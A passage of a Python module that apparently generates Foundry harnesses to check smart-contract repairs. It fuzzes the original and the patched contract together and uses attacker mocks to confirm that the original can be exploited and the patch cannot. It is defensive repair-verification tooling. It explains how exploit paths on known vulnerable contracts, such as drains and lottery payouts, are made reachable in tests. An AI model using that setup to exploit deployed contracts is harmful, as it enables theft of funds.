"""Differential harness synthesis.

Emits a Foundry test that deploys the original and the patched contract side by side,
drives both from one fuzzed input stream, and compares observable behaviour.

The CONDITIONAL case is the one with no prior art. It needs two actors:

  * a benign actor, under which the two contracts must be indistinguishable -- the "did
    the repair break anything else" question;
  * an adversarial actor (a malicious mock selected from the Slither finding that
    motivated the repair), under which the original must be exploitable and the patched
    must not -- the "did the repair actually do something" question.

GasAgent's consistency check has only the first actor, so a no-op repair passes it.

Entrypoint enumeration is ABI-driven: every public/external function whose parameters are
all fuzzable becomes a `testDiff_`. Functions taking structs, nested arrays or contract
types are skipped rather than guessed at -- a harness that does not compile teaches
nothing, and a wrong `abi.encodeWithSignature` silently tests the fallback function
instead of the target, which is worse than skipping.
"""
from __future__ import annotations

import re
from dataclasses import dataclass, field
from pathlib import Path

from ..kg.schema import EquivalenceMode
from .equivalence import ComparisonPolicy

# Value types plus the dynamic types with a stable ABI encoding. Deliberately excludes
# tuples/structs, nested arrays, contract and enum types.
_ELEMENTARY = re.compile(
    r"^(?:u?int(?:8|16|24|32|40|48|56|64|72|80|88|96|104|112|120|128|136|144|152|160"
    r"|168|176|184|192|200|208|216|224|232|240|248|256)?"
    r"|address(?:\s+payable)?|bool|string|bytes(?:[1-9]|1[0-9]|2[0-9]|3[0-2])?)$"
)


def is_fuzzable(type_str: str) -> bool:
    """Whether Foundry's fuzzer can generate this parameter type.

    Exactly one level of dynamic array is allowed. Recursing here instead would peel
    `uint256[][]` down to `uint256` and accept it, and a nested array in an
    `abi.encodeWithSignature` harness produces a call that silently misses the target.
    """
    t = type_str.strip()
    if t.endswith("[]"):
        t = t[:-2]
        if t.endswith("]"):                   # nested, or a fixed-size inner array
            return False
    return bool(_ELEMENTARY.match(t))


def abi_type(type_str: str) -> str:
    """Canonical ABI spelling: `address payable` encodes as `address`."""
    return type_str.replace("address payable", "address").strip()


def _needs_location(solidity_type: str) -> bool:
    """Whether a parameter of this type must name a data location.

    Dynamic arrays, `bytes` and `string` are reference types; value types are not, and
    annotating them is itself an error. `bytes32` is a value type despite the prefix.
    """
    t = solidity_type.strip()
    return t.endswith("[]") or t in ("bytes", "string")


@dataclass
class Entrypoint:
    name: str
    sig: str                                   # canonical, e.g. "transfer(address,uint256)"
    params: list[tuple[str, str]] = field(default_factory=list)   # (solidity type, arg name)
    is_payable: bool = False
    is_view: bool = False
    # Whether the body hands ether to an arbitrary address. This is what identifies a
    # withdrawal, and it is the only reliable way to point an adversarial actor at one:
    # names vary (`withdraw`, `Collect`, `CashOut`, `payout`) and mutability does not
    # distinguish a withdrawal from a setter.
    sends_value: bool = False

    @property
    def decl(self) -> str:
        """Parameter list for the generated test function.

        Reference types need an explicit data location: `address[] a2` is a compile
        error, `address[] memory a2` is not. Omitting it broke every harness for a
        function taking an array, `bytes` or `string` -- 32 of the 40 compile failures in
        the adversarial-reach sweep were this one line.
        """
        return ", ".join(f"{t}{' memory' if _needs_location(t) else ''} {_local(n)}"
                         for t, n in self.params)

    @property
    def call_args(self) -> str:
        return "".join(f", {_local(n)}" for _, n in self.params)


def _local(name: str) -> str:
    """A contract's parameter name, made safe to declare inside a generated test.

    The harness names its own state `a`, `b` (the two deployments) and `c` (the gas
    probe's), and a fuzz test declares the function's parameters by their real names, so
    a parameter called `a`, `b` or `c` shadowed the deployment. Usually that fails to
    compile -- `arbitrary_location_write_simple`'s `uint c` made the gas probe unbuildable
    -- but not always: `Caller.callAddress(address a)` compiled, and its benign test called
    the fuzzed address instead of the original contract, then compared that with the
    patch. A prefix no generated identifier uses ends both. The real name is kept on
    `params`, where the actor heuristics read it (a deadline is recognised by its name).
    """
    return f"p_{name}"


def entrypoints(contract) -> list[Entrypoint]:
    """Fuzzable public/external functions of a Slither contract."""
    out: list[Entrypoint] = []
    for fn in contract.functions_entry_points:
        if fn.is_constructor or fn.is_fallback or fn.is_receive:
            continue
        types = [abi_type(str(p.type)) for p in fn.parameters]
        if not all(is_fuzzable(t) for t in types):
            continue
        body = getattr(fn.source_mapping, "content", "") or ""
        out.append(Entrypoint(
            name=fn.name,
            sig=f"{fn.name}({','.join(types)})",
            params=[(t, (pr.name or f"a{i}"))
                    for i, (t, pr) in enumerate(zip(types, fn.parameters))],
            is_payable=bool(fn.payable),
            is_view=bool(fn.view or fn.pure),
            sends_value=bool(re.search(
                r"\.call\s*\.\s*value\s*\(|\.call\s*{[^}]*value|\.send\s*\(|\.transfer\s*\(",
                body)),
        ))
    return out


def getter_entrypoints(contract, taken: list[Entrypoint]) -> list[Entrypoint]:
    """The compiler's getters for public value-typed state, for the gas probe alone.

    Reading such a variable is what `immutable` and `constant` make cheaper, and it is a
    call nothing else in the probe makes: `functions_entry_points` has no getters. So the
    model's correct `address public immutable factory` on `Vault` measured zero on every
    probe, was verified, and was then refused as "no gas improvement".
    """
    names = {e.name for e in taken}
    out: list[Entrypoint] = []
    for v in contract.state_variables:
        if (v.visibility == "public" and v.name not in names
                and is_fuzzable(abi_type(str(v.type)))
                and not str(v.type).startswith(("mapping", "bytes", "string"))
                and not str(v.type).endswith("]")):
            names.add(v.name)
            out.append(Entrypoint(name=v.name, sig=f"{v.name}()", is_view=True))
    return out


_CTOR_DEFAULTS = {
    "address": "address(this)", "bool": "true", "string": '"s"', "bytes": "hex\"\"",
}


def ctor_encoded_args(contract) -> str:
    """The constructor's arguments as appended calldata, for bytecode deployment.

    The typed path writes `new Orig(address(this))`; the bytecode path called
    `_deploy(ORIG_CODE, 0)` and appended nothing, so a constructor expecting arguments
    read zeros. `Phishable(address _owner)` was therefore deployed with `owner ==
    address(0)`, its `require(tx.origin == owner)` could never pass, and the contract was
    reported un-exploitable -- when in fact nobody owned it.

    Creation bytecode takes its arguments as ABI-encoded bytes appended to the code,
    which is what `bytes.concat` does here, and `address(this)` is only known at run time
    so it cannot be baked into the hex literal.
    """
    if contract is None:
        return '""'
    args = default_ctor_args(contract)
    return f"abi.encode({args})" if args else '""'


def constructor_value_option(contract) -> str:
    """The value call option for `new C{value: 1 ether}()`, or empty when non-payable.

    Solidity rejects `new C{value: 0}()` outright when the constructor is not payable,
    so the option has to be absent rather than zero. Emitting it unconditionally broke
    every STRICT harness for an ordinary contract -- the Vault benchmark went from
    JOR 1.0 to 0.0 with no error surfaced, because a harness that fails to compile is
    reported as "equivalence not established".

    The braces here are single. Doubling them is right *inside* a format template, where
    `{{` is an escaped literal brace, and wrong for a value being substituted *into* one:
    `str.format` copies arguments verbatim, so `{{value: 1 ether}}` reached the harness
    as `new Orig{{value: 1 ether}}()`. That is a syntax error, and it silently disabled
    verification for every payable-constructor contract -- the whole CONDITIONAL path,
    since a contract that holds funds is exactly the kind that gets a reentrancy repair.
    """
    return "{value: 1 ether}" if _ctor_is_payable(contract) else ""


def _ctor_is_payable(contract) -> bool:
    ctor = contract.constructor if contract is not None else None
    return bool(ctor is not None and ctor.payable)


def constructor_value(contract) -> str:
    """Ether to send with deployment, as a bare amount (bytecode path).

    A payable constructor usually *demands* it -- SmartBugs'
    `GuessTheRandomNumberChallenge` does `require(msg.value == 1 ether)` -- so deploying
    with zero reverts, `setUp` never completes, and the whole harness reports zero tests
    rather than a failure anyone would notice.
    """
    return "1 ether" if _ctor_is_payable(contract) else "0"


def origin_prank(contract) -> str:
    """A `vm.prank` making the test contract both `msg.sender` and `tx.origin`, or "".

    Emitted before a deployment when the constructor -- or a modifier on it -- reads
    `tx.origin`. SmartBugs' `PoCGame` guards its constructor with `onlyRealPeople`,
    `require(msg.sender == tx.origin)`; deployed from the test contract, `msg.sender` is
    that contract and `tx.origin` is forge's default sender, so `setUp` reverted, the gas
    probe wrote no snapshot, and two contracts were lost before any patch was planned.
    Pranking both to the deployer keeps ownership exactly where it is for every other
    constructor -- the test contract -- and only makes the origin agree with it. A
    constructor that never reads `tx.origin` gets no prank, so nothing else moves.
    """
    ctor = contract.constructor if contract is not None else None
    if ctor is None:
        return ""
    reads = list(getattr(ctor, "solidity_variables_read", []) or [])
    for m in getattr(ctor, "modifiers", []) or []:
        reads += list(getattr(m, "solidity_variables_read", []) or [])
    if any(getattr(v, "name", str(v)) == "tx.origin" for v in reads):
        return "vm.prank(address(this), address(this));\n        "
    return ""


def default_ctor_args(contract) -> str:
    """Deterministic constructor arguments so the harness can deploy both contracts.

    A guess, and stated as one: a constructor that validates its arguments may reject
    these. The alternative -- refusing to emit a harness for any contract with a
    constructor -- would exclude most real code.
    """
    ctor = contract.constructor
    if ctor is None or not ctor.parameters:
        return ""
    args: list[str] = []
    for p in ctor.parameters:
        t = abi_type(str(p.type))
        if t in _CTOR_DEFAULTS:
            args.append(_CTOR_DEFAULTS[t])
        elif t.startswith(("uint", "int")):
            args.append("1")
        elif t.startswith("bytes"):
            args.append(f"{t}(0)")
        else:
            args.append(f"{t}(0)")
    return ", ".join(args)


# --------------------------------------------------------------------------------------
# Legacy-compatible deployment
# --------------------------------------------------------------------------------------

# forge-std requires >= 0.8.13, and Solidity refuses to compile one unit spanning
# incompatible pragma ranges. A harness that imports the contract's *type* therefore
# cannot be built for anything older -- which excludes almost every contract in every
# real vulnerability dataset, and so excludes the entire population this project exists
# to help.
#
# The harness never needs the type. Every interaction already goes through
# `address(x).call(abi.encodeWithSignature(...))`; only `new Orig(...)` requires it. So
# for older contracts both variants are compiled by their own solc and deployed from raw
# creation bytecode, and the harness holds plain addresses. Verification becomes
# version-agnostic: any two contracts can be compared, whatever they are written in,
# because the comparison is defined over the ABI rather than over Solidity types.
FORGE_STD_MIN = (0, 8, 13)

# Timestamps the adversary is allowed to choose between. 15 covers the modular conditions
# these contracts use (`now % 15`, parity of a hash of `now`) without multiplying the cost
# of every adversarial test by more than that.
WARP_WINDOW = 15

# Only these actors gain anything from block-time search. Sweeping the window for every
# class multiplies each adversarial test by WARP_WINDOW for no benefit, and the
# access-control actor -- which probes a dozen entrypoints per attempt -- ran out of gas
# doing it.
TIME_SENSITIVE_DETECTORS = frozenset({
    "timestamp", "block-other-parameters", "weak-prng",
})


def finding_facts(f: dict) -> dict:
    """Normalise a finding to the keys the harness templates and actor tables use.

    There are two shapes in play and nothing reconciled them. Slither's JSON names the
    detector `check` and puts the offending function in `elements[0]["name"]`; everything
    here is keyed on `detector`, `target` and `fn`. The production path
    (`optimise._verify` -> `synthesise`) passes raw Slither findings, so `f.get("detector")`
    was always `None` there, with three consequences that all failed silently:

      * `select_attacker` matched nothing and fell through to the reentrancy actor for
        *every* vulnerability class, so the access-control, unchecked-call,
        weak-randomness and timestamp actors were unreachable in the real pipeline.
      * `warp_window_for` never saw a time-sensitive detector, so the timestamp actor
        never got the warp window that is its entire capability -- which is why
        `time_manipulation` measured 0% adversarial reach.
      * Every generated adversarial test documented itself as "? on ?".

    The actor suite was only ever exercised through scripts/validate_attackers.py, which
    builds this shape by hand -- so the measured per-class reach described actors that
    the pipeline could not select. Accepting both shapes is deliberate: that script and
    its recorded results stay valid, and Slither findings now work too.
    """
    detector = f.get("detector") or f.get("check") or ""
    target = f.get("target") or ""
    if not target:
        elements = f.get("elements") or []
        # The function element is the one worth naming; a `node` element is a source
        # line, which makes neither a readable label nor a Solidity identifier.
        fn_el = next((e for e in elements if e.get("type") == "function"), None)
        target = (fn_el or (elements[0] if elements else {})).get("name", "")
    fn = re.sub(r"\W", "_", f.get("fn") or target) or "case"
    if fn[0].isdigit():
        fn = f"_{fn}"
    return {"detector": detector, "target": target or "?", "fn": fn}


def warp_window_for(findings: list[dict] | None) -> int:
    for f in findings or []:
        if finding_facts(f)["detector"] in TIME_SENSITIVE_DETECTORS:
            return WARP_WINDOW
    return 0


def needs_bytecode_deployment(source: str) -> bool:
    """Whether this contract is too old to be imported by a forge-std harness."""
    from ..kg.corpus import _PRAGMA

    m = _PRAGMA.search(source)
    if not m:
        return False
    versions = re.findall(r"(\d+)\.(\d+)\.(\d+)", m.group(1))
    if not versions:
        return False
    return tuple(int(x) for x in versions[0]) < FORGE_STD_MIN


def _combined_json(source: str, solc_binary) -> dict:
    """`solc --combined-json bin,bin-runtime` on one source, compiled as `C.sol`.

    The short relative name matters: a 0.4.x link placeholder is the library's fully
    qualified name cut to 36 characters, and compiled from a temporary directory under
    `/var/folders/...` the cut fell inside the path, so the placeholder no longer named
    the library at all.
    """
    import json
    import subprocess
    import tempfile

    with tempfile.TemporaryDirectory() as td:
        (Path(td) / "C.sol").write_text(source)
        proc = subprocess.run(
            [str(solc_binary), "--combined-json", "bin,bin-runtime", "C.sol"],
            capture_output=True, check=False, text=True, timeout=300, cwd=td,
        )
        if proc.returncode != 0:
            raise RuntimeError(proc.stderr[-400:])
        return json.loads(proc.stdout)


_LINK_PLACEHOLDER = re.compile(r"__(.{36})__")


def library_address(name: str) -> str:
    """A fixed address for library `name`, the same for the original and the patch."""
    import hashlib

    return hashlib.sha256(f"solsmith-library:{name}".encode()).hexdigest()[:40]


def _linked(source: str, contract: str, solc_binary) -> tuple[str, dict[str, str]]:
    """Creation bytecode with every library placeholder filled, and the libraries' code.

    A contract that calls a library's public functions compiles to bytecode with a
    placeholder where the library's address belongs; deployed as-is it is not even valid
    hex, and SmartBugs' `spank_chain_payment` (which calls `ECTools`) was lost before
    planning because its gas probe could not build. Each placeholder is replaced by
    `library_address(name)`, and the library's runtime code is returned so the harness
    can `vm.etch` it there before deploying.
    """
    data = _combined_json(source, solc_binary).get("contracts", {})
    by_name = {key.rsplit(":", 1)[-1]: value for key, value in data.items()}
    if contract not in by_name:
        raise RuntimeError(f"{contract} not found in solc output")
    code = by_name[contract]["bin"]
    libraries: dict[str, str] = {}
    for placeholder in set(_LINK_PLACEHOLDER.findall(code)):
        name = placeholder.strip("_").rsplit(":", 1)[-1]
        lib = by_name.get(name)
        if lib is None or _LINK_PLACEHOLDER.search(lib.get("bin-runtime", "")):
            raise RuntimeError(f"{contract} links library {name!r}, which this "
                               "harness cannot provide")
        libraries[name] = lib["bin-runtime"]
        code = code.replace(f"__{placeholder}__", library_address(name))
    return code, libraries


def creation_bytecode(source: str, contract: str, solc_binary) -> str:
    """Compile one contract to creation bytecode with the compiler its pragma names."""
    try:
        return _linked(source, contract, solc_binary)[0]
    except RuntimeError as exc:
        raise RuntimeError(f"solc failed for {contract}: {exc}") from None


def library_etches(source: str, contract: str, solc_binary) -> str:
    """`vm.etch` lines placing each linked library's code at its fixed address, or ""."""
    _, libraries = _linked(source, contract, solc_binary)
    return "".join(
        # `0x00` + 40 digits is a number, not an address literal, so 0.8 does not demand
        # an EIP-55 checksum for it.
        f'vm.etch(address(uint160(uint256(0x00{library_address(name)}))), '
        f'hex"{runtime}");\n        '
        for name, runtime in sorted(libraries.items()))


_DEPLOY_HELPER = """
    /// Deploy from raw creation bytecode, so the harness never needs the contract's
    /// Solidity type and is therefore not bound to its compiler version.
    function _deploy(bytes memory code, uint256 value) internal returns (address addr) {
        assembly {
            addr := create(value, add(code, 0x20), mload(code))
        }
        require(addr != address(0), "deploy failed");
    }
"""

_BYTECODE_HEADER = """// SPDX-License-Identifier: UNLICENSED
pragma solidity {pragma};

import "forge-std/Test.sol";
import {{VmSafe}} from "forge-std/Vm.sol";
"""

_BYTECODE_STRICT = _BYTECODE_HEADER + """
/// Auto-generated by SolSmith. Mode: STRICT, version-agnostic deployment.
/// The contracts under test predate forge-std's pragma floor, so they are compiled by
/// their own solc and deployed here as bytecode. Every comparison below is defined over
/// the ABI, which is what makes that sound.
contract {name} is Test {{
    address internal a;
    address internal b;

    address internal constant BENIGN = address(0xB0B);
    /// Gas each differential call is given -- the same for the original and the patch.
    /// Forwarding everything let one call starve the test: `proxy(0x0C, data)` sends to a
    /// BLS precompile, which burns all the gas it is given on malformed input, and under a
    /// 30M block the test itself then ran out of gas -- read as a benign divergence on
    /// three proxy contracts whose patches changed nothing on that path.
    uint256 internal constant CALL_GAS = 12_000_000;

    /// The deployed pair (`_not_the_pair`): an argument naming one is not the same input
    /// to both calls.
    function _mirrored(address p) internal view returns (bool) {{
        return p == address(a) || p == address(b);
    }}
    bytes internal constant ORIG_CODE = hex"{orig_code}";
    bytes internal constant PATCHED_CODE = hex"{patched_code}";

    function setUp() public {{
        // Start on a plausible date, not at timestamp 1.
        //
        // Foundry begins at `block.timestamp == 1`, and a cooldown written as
        // `now >= lastWithdraw[msg.sender] + 1 weeks` compares against a zero-valued
        // mapping entry -- so the guard needs `now >= 604800` and fails for the whole
        // run. `etherstore` is exactly that shape. Contracts that gate on an elapsed
        // interval since "never" are common, and at timestamp 1 none of them are
        // reachable. The warp loop saves and restores `block.timestamp`, so a large
        // base is harmless to it.
        vm.warp(1700000000);            // 2023-11-14, comfortably past any epoch offset
        vm.deal(address(this), 1000 ether);
        {lib_etches}{origin_prank}a = _deploy(bytes.concat(ORIG_CODE, {ctor_encoded}), {ctor_value});
        {origin_prank}b = _deploy(bytes.concat(PATCHED_CODE, {ctor_encoded}), {ctor_value});
        vm.deal(a, 10 ether);
        vm.deal(b, 10 ether);
        vm.deal(BENIGN, 100 ether);
{seed_calls}    }}

{diff_tests}
{check_tests}
{deploy_helper}{storage_helper}}}
"""

_BYTECODE_CONDITIONAL =_BYTECODE_HEADER + """import "./SolSmithAttacker.sol";

/// Auto-generated by SolSmith. Mode: CONDITIONAL, version-agnostic deployment.
contract {name} is Test {{
    address  internal a;
    address  internal b;
{actor_fields}

    address internal constant BENIGN = address(0xB0B);
    /// Gas each differential call is given -- the same for the original and the patch.
    /// Forwarding everything let one call starve the test: `proxy(0x0C, data)` sends to a
    /// BLS precompile, which burns all the gas it is given on malformed input, and under a
    /// 30M block the test itself then ran out of gas -- read as a benign divergence on
    /// three proxy contracts whose patches changed nothing on that path.
    uint256 internal constant CALL_GAS = 12_000_000;

    bytes internal constant ORIG_CODE = hex"{orig_code}";
    bytes internal constant PATCHED_CODE = hex"{patched_code}";

    function setUp() public {{
        // Start on a plausible date, not at timestamp 1.
        //
        // Foundry begins at `block.timestamp == 1`, and a cooldown written as
        // `now >= lastWithdraw[msg.sender] + 1 weeks` compares against a zero-valued
        // mapping entry -- so the guard needs `now >= 604800` and fails for the whole
        // run. `etherstore` is exactly that shape. Contracts that gate on an elapsed
        // interval since "never" are common, and at timestamp 1 none of them are
        // reachable. The warp loop saves and restores `block.timestamp`, so a large
        // base is harmless to it.
        vm.warp(1700000000);            // 2023-11-14, comfortably past any epoch offset
        vm.deal(address(this), 1000 ether);
        {lib_etches}{origin_prank}a = _deploy(bytes.concat(ORIG_CODE, {ctor_encoded}), {ctor_value});
        {origin_prank}b = _deploy(bytes.concat(PATCHED_CODE, {ctor_encoded}), {ctor_value});
        vm.deal(a, 10 ether);
        vm.deal(b, 10 ether);
{actor_init}        vm.deal(BENIGN, 100 ether);
{seed_calls}    }}

{diff_tests}
{adv_tests}
{deploy_helper}{storage_helper}}}
"""


# --------------------------------------------------------------------------------------
# Templates
# --------------------------------------------------------------------------------------

_HEADER = """// SPDX-License-Identifier: UNLICENSED
pragma solidity {pragma};

import "forge-std/Test.sol";
import {{VmSafe}} from "forge-std/Vm.sol";
import {{{orig} as Orig}} from "{orig_path}";
import {{{patched} as Patched}} from "{patched_path}";
"""

_RECEIVE_HELPER = """
    /// The harness deploys the contract under test, so it is frequently that contract's
    /// owner, `bank` or beneficiary. A test contract with no `receive` rejects a plain
    /// transfer, so the *winning* branch of a lottery reverts and the exploit can never
    /// be demonstrated -- on `EtherLotto`, `bank.transfer(FEE_AMOUNT)` pays the deployer
    /// and takes the whole payout path down with it.
    receive() external payable {}

    /// And it stands in for the contract under test's dependencies.
    ///
    /// Constructor address arguments are filled with `address(this)`, which is what
    /// makes the harness the owner and lets ownership-guarded exploits be posed at all.
    /// The same argument is often a *collaborator* rather than an owner --
    /// `U_BANK(address log)` keeps a `LogFile` it calls on every deposit -- and a typed
    /// call into a contract without that function reverts, taking `Put` down with it and
    /// leaving the actor unable to fund itself. Answering any unknown selector makes the
    /// harness a usable stub without giving up ownership. Both contracts are stubbed
    /// identically, so the differential comparison is unaffected.
    fallback() external payable {}
"""

_LOG_HELPER = """
    /// Event-log comparison.
    ///
    /// `ComparisonPolicy.compare_events` defaulted to True while nothing in the harness
    /// looked at a log, so the oracle silently under-approximated. It matters for exactly
    /// the case this project is about: caching a state variable that is written later in
    /// the same function leaves storage and returndata identical and changes only what
    /// gets emitted. Both fuzzing and the symbolic tier passed such a patch until this
    /// existed.
    ///
    /// `emitter` is deliberately not compared -- the two contracts are deployed at
    /// different addresses, so it differs by construction.
    function _assertLogsEq(Vm.Log[] memory la, Vm.Log[] memory lb) internal pure {
        assertEq(la.length, lb.length, "event count divergence");
        for (uint256 i = 0; i < la.length; ++i) {
            assertEq(la[i].topics.length, lb[i].topics.length, "topic count divergence");
            for (uint256 j = 0; j < la[i].topics.length; ++j) {
                assertEq(la[i].topics[j], lb[i].topics[j], "event topic divergence");
            }
            assertEq(keccak256(la[i].data), keccak256(lb[i].data), "event data divergence");
        }
    }
"""

_STORAGE_HELPER = """
    /// Full storage image comparison. Slot count is bounded because an unbounded sweep
    /// over a mapping-heavy contract costs more than the fuzz run it is checking.
    function _assertStorageEq() internal view {{
        for (uint256 slot = 0; slot < {n_slots}; ++slot) {{
            bytes32 va = vm.load(address(a), bytes32(slot));
            bytes32 vb = vm.load(address(b), bytes32(slot));
            if (va == vb || _sameChild(va, vb)) continue;
            assertEq(va, vb, "storage divergence");
        }}
    }}

    /// Whether two words are the corresponding contracts `a` and `b` each created.
    ///
    /// A contract that deploys a helper in its constructor -- `PrivateDeposit` creates
    /// its `Log` -- stores the helper's address, and the original's helper and the
    /// patch's are at different addresses because their deployers are. Comparing the raw
    /// words reported that as a storage divergence on every input, so a correct overflow
    /// guard was refuted as changing honest behaviour. Two words match here only if each
    /// is the address its own contract created at the *same* creation index, so a slot
    /// that points somewhere else in the patch still diverges.
    function _sameChild(bytes32 va, bytes32 vb) internal view returns (bool) {{
        if (uint256(va) >> 160 != 0 || uint256(vb) >> 160 != 0) return false;
        for (uint256 n = 1; n <= 8; ++n) {{
            if (address(uint160(uint256(va))) == vm.computeCreateAddress(address(a), n)
                && address(uint160(uint256(vb))) == vm.computeCreateAddress(address(b), n)) {{
                return true;
            }}
        }}
        return false;
    }}
"""


_MAPPED_STORAGE_HELPER = """
    /// Storage compared variable by variable. The patch moved, packed or removed a state
    /// variable -- making one `constant` takes it out of storage and moves every later
    /// variable up a slot -- so slot i of one contract is not slot i of the other, and
    /// the raw sweep would report every later variable as diverging. Each variable both
    /// contracts store is compared at its own slot and byte range in each.
    function _assertStorageEq() internal view {
__PAIRS__    }

    function _eqVar(uint256 sa, uint256 oa, uint256 sb, uint256 ob, uint256 size)
            internal view {
        uint256 wa = uint256(vm.load(address(a), bytes32(sa))) >> (oa * 8);
        uint256 wb = uint256(vm.load(address(b), bytes32(sb))) >> (ob * 8);
        if (size < 32) {
            uint256 mask = (uint256(1) << (size * 8)) - 1;
            wa &= mask;
            wb &= mask;
        }
        if (wa == wb || _sameChild(bytes32(wa), bytes32(wb))) return;
        assertEq(wa, wb, "storage divergence");
    }

    function _sameChild(bytes32 va, bytes32 vb) internal view returns (bool) {
        if (uint256(va) >> 160 != 0 || uint256(vb) >> 160 != 0) return false;
        for (uint256 n = 1; n <= 8; ++n) {
            if (address(uint160(uint256(va))) == vm.computeCreateAddress(address(a), n)
                && address(uint160(uint256(vb))) == vm.computeCreateAddress(address(b), n)) {
                return true;
            }
        }
        return false;
    }
"""


def storage_layout(slither_contract) -> list[tuple[str, int, int, int]]:
    """(variable, slot, byte offset, size) for each state variable that takes storage.

    From Slither rather than `solc --storage-layout`, which only exists from 0.5.13 --
    after most of a vulnerability corpus. Keyed by declaring contract as well as name,
    so a variable a derived contract shadows is not matched with its base's.
    """
    cu = slither_contract.compilation_unit
    out = []
    for v in slither_contract.state_variables_ordered:
        if v.is_constant or getattr(v, "is_immutable", False):
            continue
        slot, offset = cu.storage_layout_of(slither_contract, v)
        out.append((f"{v.contract.name}.{v.name}", int(slot), int(offset),
                    int(v.type.storage_size[0])))
    return out


def _original_contract(path: Path, contract: str, original_source: str):
    """The unpatched contract, analysed with plain solc.

    Forced to the solc framework: the file sits inside a Foundry project, and left to
    itself crytic-compile builds the whole project -- including the harness being
    written -- to answer a question about one file.
    """
    from slither import Slither

    from ..kg.corpus import solc_for_pragma

    solc = solc_for_pragma(original_source)
    kw = {"compile_force_framework": "solc"}
    if solc:
        kw["solc"] = str(solc)
    sl = Slither(str(path), **kw)
    return next(c for c in sl.contracts if c.name == contract)


def _original_layout(path: Path, contract: str, original_source: str):
    """The unpatched contract's storage layout."""
    return storage_layout(_original_contract(path, contract, original_source))


def layout_storage_helper(original, patched) -> str | None:
    """The variable-by-variable helper, or None when the layouts are the same."""
    if original == patched:
        return None
    a = {k: (s, o, z) for k, s, o, z in original}
    lines = "".join(
        f"        _eqVar({a[k][0]}, {a[k][1]}, {s}, {o}, {min(a[k][2], z)});   // {k}\n"
        for k, s, o, z in patched if k in a)
    return _MAPPED_STORAGE_HELPER.replace("__PAIRS__", lines)


_STRICT_TEMPLATE = _HEADER + """
/// Auto-generated by SolSmith. Mode: STRICT.
/// Obligation: for every input, the patched contract is observationally identical to
/// the original. Gas is excluded by construction -- it is the quantity we changed.
contract {name} is Test {{
    Orig    internal a;
    Patched internal b;

    address internal constant BENIGN = address(0xB0B);
    /// Gas each differential call is given -- the same for the original and the patch.
    /// Forwarding everything let one call starve the test: `proxy(0x0C, data)` sends to a
    /// BLS precompile, which burns all the gas it is given on malformed input, and under a
    /// 30M block the test itself then ran out of gas -- read as a benign divergence on
    /// three proxy contracts whose patches changed nothing on that path.
    uint256 internal constant CALL_GAS = 12_000_000;

    /// The deployed pair (`_not_the_pair`): an argument naming one is not the same input
    /// to both calls.
    function _mirrored(address p) internal view returns (bool) {{
        return p == address(a) || p == address(b);
    }}
    function setUp() public {{
        // Start on a plausible date, not at timestamp 1.
        //
        // Foundry begins at `block.timestamp == 1`, and a cooldown written as
        // `now >= lastWithdraw[msg.sender] + 1 weeks` compares against a zero-valued
        // mapping entry -- so the guard needs `now >= 604800` and fails for the whole
        // run. `etherstore` is exactly that shape. Contracts that gate on an elapsed
        // interval since "never" are common, and at timestamp 1 none of them are
        // reachable. The warp loop saves and restores `block.timestamp`, so a large
        // base is harmless to it.
        vm.warp(1700000000);            // 2023-11-14, comfortably past any epoch offset
        vm.deal(address(this), 1000 ether);
        {origin_prank}a = new Orig{ctor_value_opt}({ctor_args});
        {origin_prank}b = new Patched{ctor_value_opt}({ctor_args});
        // A drain oracle proves nothing against an empty contract, and value was only
        // sent when the *constructor* was payable -- so contracts that collect through
        // a fallback were deployed broke and nothing could be stolen from them.
        vm.deal(address(a), 10 ether);
        vm.deal(address(b), 10 ether);
        vm.deal(BENIGN, 100 ether);
        // STRICT harnesses seed for the same reason CONDITIONAL ones do, and the
        // omission here was worse than a missing feature: on a contract whose
        // entrypoints guard on prior state, every call reverted identically in both
        // variants and the harness reported equivalence without ever reaching a
        // divergent path. A vacuous pass is indistinguishable from a real one in the
        // report, so this silently weakened every STRICT result.
{seed_calls}    }}

{diff_tests}
{check_tests}
{storage_helper}}}
"""

_CONDITIONAL_TEMPLATE = _HEADER + """import "./SolSmithAttacker.sol";

/// Auto-generated by SolSmith. Mode: CONDITIONAL.
/// Two obligations, and both must hold:
///   testDiff_*  benign domain      -> original and patched agree
///   testAdv_*   adversarial domain -> original is exploitable, patched is not
/// The second is what distinguishes a repair from a no-op. No prior smart-contract
/// repair system asserts it.
contract {name} is Test {{
    Orig     internal a;
    Patched  internal b;
{actor_fields}

    address internal constant BENIGN = address(0xB0B);
    /// Gas each differential call is given -- the same for the original and the patch.
    /// Forwarding everything let one call starve the test: `proxy(0x0C, data)` sends to a
    /// BLS precompile, which burns all the gas it is given on malformed input, and under a
    /// 30M block the test itself then ran out of gas -- read as a benign divergence on
    /// three proxy contracts whose patches changed nothing on that path.
    uint256 internal constant CALL_GAS = 12_000_000;

    function setUp() public {{
        // Start on a plausible date, not at timestamp 1.
        //
        // Foundry begins at `block.timestamp == 1`, and a cooldown written as
        // `now >= lastWithdraw[msg.sender] + 1 weeks` compares against a zero-valued
        // mapping entry -- so the guard needs `now >= 604800` and fails for the whole
        // run. `etherstore` is exactly that shape. Contracts that gate on an elapsed
        // interval since "never" are common, and at timestamp 1 none of them are
        // reachable. The warp loop saves and restores `block.timestamp`, so a large
        // base is harmless to it.
        vm.warp(1700000000);            // 2023-11-14, comfortably past any epoch offset
        vm.deal(address(this), 1000 ether);
        {origin_prank}a = new Orig{ctor_value_opt}({ctor_args});
        {origin_prank}b = new Patched{ctor_value_opt}({ctor_args});
        // A drain oracle proves nothing against an empty contract, and value was only
        // sent when the *constructor* was payable -- so contracts that collect through
        // a fallback were deployed broke and nothing could be stolen from them.
        vm.deal(address(a), 10 ether);
        vm.deal(address(b), 10 ether);
        // One attacker per target: `attack` records state, and sharing an instance
        // across both contracts would let the first run's residue decide the second.
{actor_init}        vm.deal(BENIGN, 100 ether);
{seed_calls}    }}

{diff_tests}
{adv_tests}
{storage_helper}}}
"""

_DIFF_TEST = """    function testDiff_{fn}({decl}) public {{
        vm.startPrank(BENIGN);

{value_setup}        vm.recordLogs();
        (bool okA, bytes memory retA) = address(a).call{{{call_opts}}}(
            abi.encodeWithSignature("{sig}"{args}));
        Vm.Log[] memory logsA = vm.getRecordedLogs();

{value_redeal}        vm.recordLogs();
        (bool okB, bytes memory retB) = address(b).call{{{call_opts}}}(
            abi.encodeWithSignature("{sig}"{args}));
        Vm.Log[] memory logsB = vm.getRecordedLogs();

        vm.stopPrank();

{comparisons}
    }}
"""

_DIFF_TEST_NARROWING = """    /// Benign equivalence under a repair that *adds a guard*.
    ///
    /// The relation is deliberately asymmetric. A repair like an overflow check or a
